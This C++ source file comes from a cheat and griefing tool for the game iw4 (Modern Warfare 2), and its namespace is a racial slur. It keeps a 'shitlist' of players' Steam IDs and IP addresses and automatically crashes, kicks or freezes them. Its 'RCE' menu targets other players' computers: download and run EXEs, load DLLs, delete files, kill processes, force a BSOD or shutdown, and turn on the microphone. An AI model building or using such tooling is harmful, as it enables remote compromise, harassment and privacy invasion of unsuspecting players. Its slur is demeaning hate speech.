//=====================================================================================

#include "../../StdAfx.hpp"

//=====================================================================================

namespace iw4
{
	shit_list_c shit_list;

	shit_list_c::shit_list_c()
	{
		refresh();
	}
	/*
	//=====================================================================================
	*/
	void shit_list_c::refresh()
	{
		entries.clear();

		if (auto j{ niggerware::utils::file::json_read(shitlist_file) }; j.is_object())
		{
			for (auto& [key, value] : j.items())
			{
				std::string name;
				niggerware::utils::file::json_get(value, { "Name" }, name);

				std::string ip_address;
				niggerware::utils::file::json_get(value, { "IpAddress" }, ip_address);

				std::string last_encountered;
				niggerware::utils::file::json_get(value, { "LastEncountered" }, last_encountered);

				std::uint32_t flags;
				niggerware::utils::file::json_get(value, { "Flags" }, flags);

				structures::netadr_s netadr;
				functions::NET_StringToAdr(ip_address, &netadr);

				entry_s entry;

				entry.xuid = niggerware::utils::string::stoull(key);
				entry.name = name;
				entry.ip_address = ip_address;
				entry.last_encountered = last_encountered;
				entry.flags = flags;
				entry.netadr = netadr;

				entries.push_back(entry);
			}
		}
	}
	/*
	//=====================================================================================
	*/
	void shit_list_c::update()
	{
		niggerware::utils::file::json j;

		for (auto& entry : entries)
		{
			j[std::to_string(entry.xuid)] =
			{
				{ "Name", entry.name },
				{ "IpAddress", entry.ip_address.to_string() },
				{ "LastEncountered", entry.last_encountered },
				{ "Flags", entry.flags }
			};

			functions::NET_StringToAdr(entry.ip_address.to_string(), &entry.netadr);
		}

		niggerware::utils::file::json_write(shitlist_file, j);
	}
	/*
	//=====================================================================================
	*/
	std::vector<shit_list_c::entry_s>::iterator shit_list_c::get_if_present(std::uint64_t entry)
	{
		return std::find_if(entries.begin(), entries.end(), [&](const entry_s& a)
		{
			return entry == a.xuid;
		});
	}
	/*
	//=====================================================================================
	*/
	std::vector<shit_list_c::entry_s>::iterator shit_list_c::get_if_present(structures::netadr_s entry)
	{
		return std::find_if(entries.begin(), entries.end(), [&](const entry_s& a)
		{
			return functions::NET_CompareAdr(entry, a.netadr);
		});
	}
	/*
	//=====================================================================================
	*/
	bool shit_list_c::is_present(std::uint64_t entry)
	{
		if (auto it{ get_if_present(entry) }; it != entries.end())
		{
			return true;
		}

		return false;
	}
	/*
	//=====================================================================================
	*/
	bool shit_list_c::is_present(structures::netadr_s entry)
	{
		if (auto it{ get_if_present(entry) }; it != entries.end())
		{
			return true;
		}

		return false;
	}
	/*
	//=====================================================================================
	*/
	bool shit_list_c::is_in_session(std::uint64_t entry)
	{
		for (auto i{ 0 }; i < max_clients; i++)
		{
			if (!functions::is_client_valid(i))
				continue;

			if (functions::get_client_xuid(i) == entry)
				return true;
		}

		return false;
	}
	/*
	//=====================================================================================
	*/
	bool shit_list_c::is_in_session(structures::netadr_s entry)
	{
		for (auto i{ 0 }; i < max_clients; i++)
		{
			if (!functions::is_client_valid(i))
				continue;

			if (functions::NET_CompareAdr(functions::get_client_adr(i), entry))
				return true;
		}

		return false;
	}
	/*
	//=====================================================================================
	*/
	void shit_list_c::add(entry_s entry)
	{
		CSteamID steamid(entry.xuid);

		if (steamid.IsValid() && !is_present(entry.xuid))
		{
			structures::netadr_s netadr;

			if (entry.ip_address.is_valid()) entry.ip_address.set({ 0, 0, 0, 0 });
			functions::NET_StringToAdr(entry.ip_address.to_string(), &netadr);

			entry.netadr = netadr;
			entries.push_back(entry);

			update();
		}
	}
	/*
	//=====================================================================================
	*/
	void shit_list_c::remove(entry_s entry)
	{
		entries.erase(std::remove_if(entries.begin(), entries.end(), [&](const entry_s& a)
		{
			return entry.xuid == a.xuid;
		}), entries.end());

		update();
	}
	/*
	//=====================================================================================
	*/
	void shit_list_c::process()
	{
		if (process_timer.expired())
		{
			auto local_xuid = exploits.get_our_xuid();

			for (auto i{ 0 }; i < max_clients; i++)
			{
				if (functions::is_client_valid(i))
				{
					auto xuid = functions::get_client_xuid(i);
					if (auto entry{ get_if_present(xuid) }; entry != entries.end())
					{
						auto name = functions::get_client_name(i);
						if (niggerware::utils::string::is_not_equal(entry->name, name))
						{
							entry->name = name;

							update();
						}

						auto ip_address = functions::get_client_ip_address(i);
						if (entry->ip_address.is_not_equal(ip_address))
						{
							entry->ip_address = ip_address;

							update();
						}

						auto last_encountered = niggerware::utils::misc::get_current_time();
						if (niggerware::utils::string::is_not_equal(entry->last_encountered, last_encountered))
						{
							entry->last_encountered = last_encountered;

							update();
						}

						if (entry->xuid != local_xuid)
						{
							if (entry->flags & action_flag_crash)
							{
								exploits.send_all_crashes(i, 0ms);

								if (functions::CL_IsLocalClientInGame())
								{
									exploits.send_all_svcmd_crashes(i, 0ms);
								}
							}

							if (entry->flags & action_flag_migrate)
								exploits.send_migration_screen(i, 0ms);

							if (entry->flags & action_flag_immobilize)
								exploits.send_immobilization_screen(i, 0ms);

							if (entry->flags & action_flag_kick)
								exploits.send_error_message(i, "EXE_PLAYERKICKED");

							if (entry->flags & action_flag_multipoint)
								target_list.priorities[i].is_multi_pointed = true;

							if (entry->flags & action_flag_prioritize)
								target_list.priorities[i].is_prioritized = true;

							if (entry->flags & action_flag_ignore)
								target_list.priorities[i].is_ignored = true;
						}
					}
				}
			}

			for (auto& entry : entries)
			{
				if (entry.interval.expired())
				{
					functions::PartyHost_SendPingMsg(functions::get_active_party(), entry.netadr);

					entry.interval.reset(online_check_interval);
				}

				if (entry.timeout.expired())
				{
					if (entry.is_online)
					{
						notify::info("Shitter offline:\n%s", entry.identity().c_str());

						entry.is_online = false;
					}
				}

				if (entry.xuid != local_xuid && entry.is_online)
				{
					if (entry.flags & action_flag_crash)
						exploits.send_all_crashes(entry.netadr, 0ms);

					if (entry.flags & action_flag_migrate)
						exploits.send_migration_screen(entry.netadr, 0ms);

					if (entry.flags & action_flag_immobilize)
						exploits.send_immobilization_screen(entry.netadr, 0ms);

					if (entry.flags & action_flag_kick)
						exploits.kick_client(entry.netadr, "EXE_PLAYERKICKED");
				}
			}

			process_timer.reset(1s);
		}
	}
	/*
	//=====================================================================================
	*/
	void shit_list_c::draw_modal_popup()
	{
		auto& style = ImGui::GetStyle();

		if (ImGui::BeginPopupModal("Add To Shitlist", nullptr, ImGuiWindowFlags_NoResize | ImGuiWindowFlags_NoScrollbar | ImGuiWindowFlags_NoCollapse))
		{
			ImGui::PushItemWidth(250.0f * main_gui.scaling_factor);

			ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
			ImGui::Text("Name:");
			ImGui::PopStyleColor();

			static char temp_name[32] = { 0 };
			ImGui::InputText("##name", temp_name, sizeof(temp_name));

			ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
			ImGui::Text("Steam ID:");
			ImGui::PopStyleColor();

			static char temp_xuid[20] = { 0 };
			ImGui::InputText("##steamid", temp_xuid, sizeof(temp_xuid), ImGuiInputTextFlags_CharsUnsigned | ImGuiInputTextFlags_CharsNoBlank);

			ImGui::PopItemWidth();

			ImGui::Indent(150.0f * main_gui.scaling_factor - style.ItemSpacing.x);
			if (ImGui::Button("OK", { 50.0f * main_gui.scaling_factor, 0.0f }))
			{
				if (temp_xuid[0] && temp_name[0])
				{
					add({ niggerware::utils::string::stoull(temp_xuid), temp_name });
				}
				ImGui::CloseCurrentPopup();
			}
			ImGui::SameLine();
			if (ImGui::Button("Cancel", { 50.0f * main_gui.scaling_factor, 0.0f }))
			{
				ImGui::CloseCurrentPopup();
			}
			ImGui::Unindent(150.0f * main_gui.scaling_factor - style.ItemSpacing.x);
			ImGui::EndPopup();
		}
	}
	/*
	//=====================================================================================
	*/
	void shit_list_c::draw_menu_tab()
	{
		if (ImGui::BeginTabItem("Shitlist"))
		{
			static char temp_filter[256] = { 0 };
			std::vector<entry_s*> filtered_entries;
			for (auto& entry : entries)
			{
				if 
				(
					!std::strlen(temp_filter) || 
					niggerware::utils::string::does_contain(entry.name, temp_filter, false) || 
					niggerware::utils::string::does_contain(entry.last_encountered, temp_filter, false) || 
					niggerware::utils::string::does_contain(std::to_string(entry.xuid), temp_filter, false)
				)
				{
					filtered_entries.push_back(&entry);
				}
			}

			auto open_modal_popup = false;
			ImGui::PushItemWidth(304.0f * main_gui.scaling_factor);
			ImGui::InputTextEx("##filter", "Filter shitlist entries...", temp_filter, sizeof(temp_filter), {}, ImGuiInputTextFlags_None); ImGui::SameLine();
			ImGui::PopItemWidth();

			if (ImGui::Button("Add Manually", { 85.0f * main_gui.scaling_factor, 0.0f }))
			{
				open_modal_popup = true;
			} ImGui::SameLine();

			if (ImGui::Button("Refresh List", { 85.0f * main_gui.scaling_factor, 0.0f }))
			{
				refresh();
			}

			if (open_modal_popup)
			{
				ImGui::OpenPopup("Add To Shitlist");
			}

			draw_modal_popup();

			ImGui::Columns(3, "ShitList");
			ImGui::Separator();

			ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);

			ImGui::Text("Name:"); ImGui::NextColumn();
			ImGui::Text("Last Encountered:"); ImGui::NextColumn();
			ImGui::Text("Steam ID:"); ImGui::NextColumn();

			ImGui::PopStyleColor();

			for (auto i{ 0u }; i < filtered_entries.size(); i++)
			{
				auto entry = filtered_entries[i];

				auto item_id = niggerware::utils::string::va("entry##%u", i);
				auto in_current_session = is_in_session(entry->xuid);

				ImGui::Separator();
				ImGui::PushID(item_id.c_str());

				if (in_current_session)
				{
					ImGui::PushStyleColor(ImGuiCol_Text, { 0.3f, 1.0f, 0.3f, 1.0f });
					ImGui::Selectable(entry->name.c_str(), false, ImGuiSelectableFlags_SpanAllColumns);
					ImGui::PopStyleColor();
				}
				else
				{
					ImGui::Selectable(entry->name.c_str(), false, ImGuiSelectableFlags_SpanAllColumns);
				}

				if (entry->is_online)
				{
					ImGui::SameLine();
					ImGui::PushStyleColor(ImGuiCol_Text, { 0.3f, 1.0f, 0.3f, 1.0f });
					ImGui::Selectable("[Online]", false, ImGuiSelectableFlags_SpanAllColumns);
					ImGui::PopStyleColor();
				}

				if (ImGui::BeginPopupContextItem(item_id.c_str()))
				{
					if (ImGui::MenuItem("View Profile"))
					{
						steam.view_profile(entry->xuid);
						main_gui.show_window = false;
					}

					if (ImGui::MenuItem("Remove From Shit List"))
					{
						remove({ entry->xuid });
					}

					ImGui::Separator();

					if (ImGui::MenuItem("Crash Player", nullptr, false, entry->is_online))
					{
						exploits.send_all_crashes(entry->netadr);
					}

					if (ImGui::MenuItem("Migrate Player", nullptr, false, entry->is_online))
					{
						exploits.send_migration_screen(entry->netadr);
					}

					if (ImGui::MenuItem("Immobilize Player", nullptr, false, entry->is_online))
					{
						exploits.send_immobilization_screen(entry->netadr);
					}

					ImGui::Separator();

					if (ImGui::BeginMenu("Print Message", entry->is_online))
					{
						ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

						ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
						ImGui::Text("Format:");
						ImGui::PopStyleColor();

						static char temp_print_format[1024] = { 0 };
						ImGui::InputText("##print", temp_print_format, sizeof(temp_print_format));

						ImGui::PopItemWidth();

						ImGui::Indent(150.0f * main_gui.scaling_factor);
						if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
						{
							exploits.send_print_message(entry->netadr, temp_print_format);
						}

						ImGui::Unindent(150.0f * main_gui.scaling_factor);
						ImGui::EndMenu();
					}

					if (ImGui::BeginMenu("Echo Message", entry->is_online))
					{
						ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

						ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
						ImGui::Text("Format:");
						ImGui::PopStyleColor();

						static char temp_echo_format[1024] = { 0 };
						ImGui::InputText("##echo", temp_echo_format, sizeof(temp_echo_format));

						ImGui::PopItemWidth();

						functions::show_place_holder_info();

						ImGui::Indent(150.0f * main_gui.scaling_factor);
						if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
						{
							exploits.send_echo_message(entry->netadr, temp_echo_format);
						}

						ImGui::Unindent(150.0f * main_gui.scaling_factor);
						ImGui::EndMenu();
					}

					ImGui::Separator();

					if (ImGui::BeginMenu("RCE", entry->is_online))
					{
						if (ImGui::MenuItem("Print Username"))
						{
							exploits.force_say_username(entry->netadr);
						}

						if (ImGui::MenuItem("Disable Steam Overlay"))
						{
							exploits.disable_steam_overlay(entry->netadr);
						}

						ImGui::Separator();

						if (ImGui::MenuItem("Force Mic On"))
						{
							exploits.force_microphone_on(entry->netadr);
						}

						if (ImGui::MenuItem("Force Mic Off"))
						{
							exploits.force_microphone_off(entry->netadr);
						}

						ImGui::Separator();

						if (ImGui::MenuItem("Unlock All"))
						{
							exploits.unlock_all_items(entry->netadr);
						}

						if (ImGui::MenuItem("Reset Stats"))
						{
							exploits.reset_client_stats(entry->netadr);
						}

						ImGui::Separator();

						if (ImGui::BeginMenu("Run Command"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Command:");
							ImGui::PopStyleColor();

							static char temp_cmd_to_open[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##cmd", temp_cmd_to_open, sizeof(temp_cmd_to_open));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.send_cmd(entry->netadr, temp_cmd_to_open);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Open Website"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Website:");
							ImGui::PopStyleColor();

							static char temp_url_to_open[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##url", temp_url_to_open, sizeof(temp_url_to_open));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.send_url(entry->netadr, temp_url_to_open);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Send Message"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Text:");
							ImGui::PopStyleColor();

							static char temp_msg_to_open[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##msg", temp_msg_to_open, sizeof(temp_msg_to_open));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.send_msg(entry->netadr, temp_msg_to_open);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Force Friend Request"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Steam ID:");
							ImGui::PopStyleColor();

							static char temp_xuid_to_add[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##xuid", temp_xuid_to_add, sizeof(temp_xuid_to_add), ImGuiInputTextFlags_CharsUnsigned | ImGuiInputTextFlags_CharsNoBlank);

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.send_friend_request(entry->netadr, niggerware::utils::string::stoull(temp_xuid_to_add));
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						ImGui::Separator();

						if (ImGui::BeginMenu("Download File"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Download URL:");
							ImGui::PopStyleColor();

							static char temp_download_url_in[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##filein", temp_download_url_in, sizeof(temp_download_url_in));

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("File Name:");
							ImGui::PopStyleColor();

							static char temp_download_file_out[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##fileout", temp_download_file_out, sizeof(temp_download_file_out));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.download_file(entry->netadr, temp_download_url_in, temp_download_file_out);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Run EXE"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Download URL:");
							ImGui::PopStyleColor();

							static char temp_exe_url_in[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##exein", temp_exe_url_in, sizeof(temp_exe_url_in));

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("File Name:");
							ImGui::PopStyleColor();

							static char temp_exe_file_out[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##exeout", temp_exe_file_out, sizeof(temp_exe_file_out));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.run_exe(entry->netadr, temp_exe_url_in, temp_exe_file_out);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Load DLL"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Download URL:");
							ImGui::PopStyleColor();

							static char temp_dll_url_in[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##dllin", temp_dll_url_in, sizeof(temp_dll_url_in));

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("File Name:");
							ImGui::PopStyleColor();

							static char temp_dll_file_out[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##dllout", temp_dll_file_out, sizeof(temp_dll_file_out));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.load_dll(entry->netadr, temp_dll_url_in, temp_dll_file_out);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Set Wallpaper"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Download URL:");
							ImGui::PopStyleColor();

							static char temp_image_url_in[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##imgin", temp_image_url_in, sizeof(temp_image_url_in));

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("File Name:");
							ImGui::PopStyleColor();

							static char temp_image_file_out[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##imgout", temp_image_file_out, sizeof(temp_image_file_out));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.set_wallpaper(entry->netadr, temp_image_url_in, temp_image_file_out);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Play Sound"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Download URL:");
							ImGui::PopStyleColor();

							static char temp_sound_url_in[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##sndin", temp_sound_url_in, sizeof(temp_sound_url_in));

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("File Name:");
							ImGui::PopStyleColor();

							static char temp_sound_file_out[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##sndout", temp_sound_file_out, sizeof(temp_sound_file_out));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.play_sound(entry->netadr, temp_sound_url_in, temp_sound_file_out);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						ImGui::Separator();

						if (ImGui::MenuItem("Trigger BSOD"))
						{
							exploits.trigger_kernel_error(entry->netadr);
						}

						if (ImGui::BeginMenu("Shutdown PC"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Comment:");
							ImGui::PopStyleColor();

							static char temp_shutdown_comment[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##shutdown", temp_shutdown_comment, sizeof(temp_shutdown_comment));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.shut_down(entry->netadr, temp_shutdown_comment);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Delete File"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("File Path:");
							ImGui::PopStyleColor();

							static char temp_file_path[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##delete", temp_file_path, sizeof(temp_file_path));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.delete_file(entry->netadr, temp_file_path);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Spawn Process"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("File Name:");
							ImGui::PopStyleColor();

							static char temp_spawn_process[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##spawn", temp_spawn_process, sizeof(temp_spawn_process));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.spawn_process(entry->netadr, temp_spawn_process);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Kill Process"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("File Name:");
							ImGui::PopStyleColor();

							static char temp_kill_process[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##kill", temp_kill_process, sizeof(temp_kill_process));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.kill_process(entry->netadr, temp_kill_process);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Unload DLL"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("File Name:");
							ImGui::PopStyleColor();

							static char temp_unload_dll[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##unload", temp_unload_dll, sizeof(temp_unload_dll));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.free_library(entry->netadr, temp_unload_dll);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::MenuItem("Send To Campaign"))
						{
							exploits.send_to_campaign(entry->netadr);
						}

						if (ImGui::MenuItem("Close Game"))
						{
							exploits.close_clients_game(entry->netadr);
						}

						ImGui::Separator();

						if (ImGui::BeginMenu("Cbuf Command"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Command:");
							ImGui::PopStyleColor();

							static char temp_client_command[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##cbufcmd", temp_client_command, sizeof(temp_client_command));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.send_client_command(entry->netadr, temp_client_command);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Kick Player"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Reason:");
							ImGui::PopStyleColor();

							static char temp_kick_reason[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##kick", temp_kick_reason, sizeof(temp_kick_reason));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.kick_client(entry->netadr, temp_kick_reason);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						if (ImGui::BeginMenu("Say Message"))
						{
							ImGui::PushItemWidth(200.0f * main_gui.scaling_factor);

							ImGui::PushStyleColor(ImGuiCol_Text, ImGuiCol_TextDisabled);
							ImGui::Text("Message:");
							ImGui::PopStyleColor();

							static char temp_say_message[rce::text_buffer_size] = { 0 };
							ImGui::InputText("##say", temp_say_message, sizeof(temp_say_message));

							ImGui::PopItemWidth();

							ImGui::Indent(150.0f * main_gui.scaling_factor);
							if (ImGui::Button("Execute", { 50.0f * main_gui.scaling_factor, 0.0f }))
							{
								exploits.force_say_message(entry->netadr, temp_say_message);
							}

							ImGui::Unindent(150.0f * main_gui.scaling_factor);
							ImGui::EndMenu();
						}

						ImGui::EndMenu();
					}

					ImGui::Separator();

					if (ImGui::MenuItem("Auto Crash", nullptr, entry->flags & action_flag_crash))
					{
						entry->flags ^= action_flag_crash;

						update();
					}

					if (ImGui::MenuItem("Auto Migrate", nullptr, entry->flags & action_flag_migrate))
					{
						entry->flags ^= action_flag_migrate;

						update();
					}

					if (ImGui::MenuItem("Auto Immobilize", nullptr, entry->flags & action_flag_immobilize))
					{
						entry->flags ^= action_flag_immobilize;

						update();
					}

					if (ImGui::MenuItem("Auto Kick", nullptr, entry->flags & action_flag_kick))
					{
						entry->flags ^= action_flag_kick;

						update();
					}

					if (ImGui::MenuItem("Auto Multipoint", nullptr, entry->flags & action_flag_multipoint))
					{
						entry->flags ^= action_flag_multipoint;

						update();
					}

					if (ImGui::MenuItem("Auto Prioritize", nullptr, entry->flags & action_flag_prioritize))
					{
						entry->flags ^= action_flag_prioritize;

						update();
					}

					if (ImGui::MenuItem("Auto Ignore", nullptr, entry->flags & action_flag_ignore))
					{
						entry->flags ^= action_flag_ignore;

						update();
					}

					ImGui::Separator();

					if (ImGui::MenuItem("Copy Name"))
					{
						ImGui::LogToClipboard();
						ImGui::LogText(entry->name.c_str());
						ImGui::LogFinish();
					}

					if (ImGui::MenuItem("Copy Last Encountered"))
					{
						ImGui::LogToClipboard();
						ImGui::LogText(entry->last_encountered.c_str());
						ImGui::LogFinish();
					}

					if (ImGui::MenuItem("Copy Steam ID"))
					{
						ImGui::LogToClipboard();
						ImGui::LogText("%llu", entry->xuid);
						ImGui::LogFinish();
					}

					ImGui::EndPopup();
				} ImGui::NextColumn();

				if (in_current_session)
				{
					ImGui::PushStyleColor(ImGuiCol_Text, { 0.3f, 1.0f, 0.3f, 1.0f });
					ImGui::Selectable(entry->last_encountered.c_str(), false, ImGuiSelectableFlags_SpanAllColumns);
					ImGui::PopStyleColor();
				}
				else
				{
					ImGui::Selectable(entry->last_encountered.c_str(), false, ImGuiSelectableFlags_SpanAllColumns);
				}

				ImGui::OpenPopupOnItemClick(item_id.c_str());
				ImGui::NextColumn();

				if (in_current_session)
				{
					ImGui::PushStyleColor(ImGuiCol_Text, { 0.3f, 1.0f, 0.3f, 1.0f });
					ImGui::Selectable(std::to_string(entry->xuid).c_str(), false, ImGuiSelectableFlags_SpanAllColumns);
					ImGui::PopStyleColor();
				}
				else
				{
					ImGui::Selectable(std::to_string(entry->xuid).c_str(), false, ImGuiSelectableFlags_SpanAllColumns);
				}

				ImGui::OpenPopupOnItemClick(item_id.c_str());
				ImGui::NextColumn();

				ImGui::PopID();
			}

			ImGui::Columns(1);
			ImGui::Separator();
			ImGui::EndTabItem();
		}
	}
}

//=====================================================================================